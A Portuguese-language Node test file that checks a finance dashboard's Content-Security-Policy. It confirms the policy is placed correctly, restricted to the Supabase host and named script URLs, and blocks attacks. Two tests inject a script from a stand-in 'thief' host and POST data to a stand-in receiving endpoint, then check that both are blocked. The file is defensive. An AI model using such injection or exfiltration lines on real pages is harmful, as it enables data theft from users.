// Trava de segurança (Content-Security-Policy no index.html): o navegador só roda o código do próprio site e da
// biblioteca do Supabase, e só manda dados para o banco do painel. Dados inventados, Supabase de mentira.
const { describe, it, before, after } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { iniciarServidor, abrirNavegador, abrirPagina } = require("./helpers");
const { docs } = require("./dados");

const RAIZ = path.join(__dirname, "..");
const html = fs.readFileSync(path.join(RAIZ, "index.html"), "utf8");
const configJs = fs.readFileSync(path.join(RAIZ, "config.js"), "utf8");

// As regras da trava, uma por nome: { "script-src": ["'self'", ...], ... }
function regras() {
  const m = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/);
  assert.ok(m, "o index.html não tem a trava (Content-Security-Policy)");
  return Object.fromEntries(
    m[1]
      .split(";")
      .map((r) => r.trim().split(/\s+/))
      .filter((r) => r[0])
      .map(([nome, ...valores]) => [nome, valores]),
  );
}

let servidor, url, navegador;
before(async () => {
  ({ servidor, url } = await iniciarServidor());
  navegador = await abrirNavegador();
});
after(async () => {
  await navegador.close();
  servidor.close();
});

/** Abre a página guardando cada bloqueio da trava, roda o teste e confere que o console ficou sem erros. */
async function comPagina(opcoes, teste) {
  const ctx = await abrirPagina(navegador, url, { docs, ...opcoes });
  try {
    await teste(ctx);
    assert.deepEqual(ctx.erros, [], "o console da página mostrou erros");
  } finally {
    await ctx.page.close();
  }
}
const bloqueios = (page) => page.evaluate(() => window.__bloqueios || []);
const guardaBloqueios = (page) =>
  page.evaluate(() => {
    window.__bloqueios = [];
    document.addEventListener("securitypolicyviolation", (e) => window.__bloqueios.push(e.violatedDirective + " " + e.blockedURI));
  });

describe("a trava no index.html", () => {
  it("vem antes de qualquer script ou estilo", () => {
    const trava = html.indexOf("Content-Security-Policy");
    assert.ok(trava >= 0, "o index.html não tem a trava (Content-Security-Policy)");
    for (const tag of ["<script", "<link rel=\"stylesheet\"", "<link rel=\"preload\""])
      assert.ok(trava < html.indexOf(tag), `a trava precisa vir antes de ${tag}`);
  });

  it("deixa o painel falar só com o banco que está no config.js", () => {
    const banco = configJs.match(/supabaseUrl:\s*"([^"]+)"/)[1];
    assert.deepEqual(regras()["connect-src"], ["'self'", banco]);
  });

  it("libera só os scripts de fora que o index.html carrega, pelo endereço exato", () => {
    const deFora = [...html.matchAll(/<script src="(https:[^"]+)"/g)].map((m) => m[1]);
    assert.ok(deFora.length > 0);
    assert.deepEqual(regras()["script-src"], ["'self'", ...deFora]);
  });

  it("não aceita script escrito no meio da página nem plugins", () => {
    const r = regras();
    assert.ok(!r["script-src"].includes("'unsafe-inline'") && !r["script-src"].includes("'unsafe-eval'"));
    assert.deepEqual(r["object-src"], ["'none'"]);
    assert.deepEqual(r["base-uri"], ["'none'"]);
  });
});

describe("com a trava ligada", () => {
  for (const rota of ["#/inicio", "#/mes", "#/ano", "#/reserva"])
    it(`a tela ${rota.slice(2)} abre sem nada bloqueado`, () =>
      // Cada bloqueio da trava aparece como erro no console, que comPagina confere.
      comPagina({ rota }, ({ page }) =>
        page.waitForFunction(() => !document.body.classList.contains("carregando")),
      ));

  it("o leitor de PDF continua funcionando", () =>
    comPagina({ rota: "#/mes" }, async ({ page }) => {
      await page.waitForFunction(() => !document.body.classList.contains("carregando"));
      await guardaBloqueios(page);
      await page.click(".mes__acoes [data-arquivos]");
      await page.waitForSelector("#arquivos:not([hidden])");
      await page.setInputFiles("#arq-input", {
        name: "fatura-santander.pdf",
        mimeType: "application/pdf",
        buffer: fs.readFileSync(path.join(__dirname, "arquivos", "fatura-santander.pdf")),
      });
      await page.waitForFunction(() => {
        const s = document.querySelector("#arquivos .arquivo");
        return s && !/Lendo/.test(s.textContent);
      });
      assert.doesNotMatch(await page.textContent("#arquivos .arquivo"), /Não deu|não sei ler/i);
      assert.deepEqual(await bloqueios(page), []);
    }));

  it("bloqueia script de outro site", () =>
    comPagina({ rota: "#/inicio" }, async ({ page, erros }) => {
      await guardaBloqueios(page);
      const rodou = await page.evaluate(
        () =>
          new Promise((ok) => {
            const s = document.createElement("script");
            s.src = "https://exemplo.invalid/ladrao.js";
            s.onload = () => ok(true);
            s.onerror = () => ok(false);
            document.head.append(s);
          }),
      );
      assert.equal(rodou, false);
      assert.ok((await bloqueios(page)).some((b) => b.startsWith("script-src")));
      // O navegador avisa cada bloqueio no console: é por isso que as telas acima pegariam qualquer bloqueio.
      assert.ok(erros.some((e) => /Content Security Policy/.test(e)), "o bloqueio não apareceu no console");
      erros.length = 0; // aqui o bloqueio é o esperado
    }));

  it("bloqueia o envio de dados para outro endereço", () =>
    comPagina({ rota: "#/inicio" }, async ({ page, erros, requisicoes }) => {
      await guardaBloqueios(page);
      const enviou = await page.evaluate(() =>
        fetch("https://exemplo.invalid/recebe", { method: "POST", body: "números" }).then(
          () => true,
          () => false,
        ),
      );
      assert.equal(enviou, false);
      assert.ok((await bloqueios(page)).some((b) => b.startsWith("connect-src")));
      assert.ok(!requisicoes.some((r) => r.includes("exemplo.invalid")), "o pedido chegou a sair do navegador");
      erros.length = 0;
    }));
});
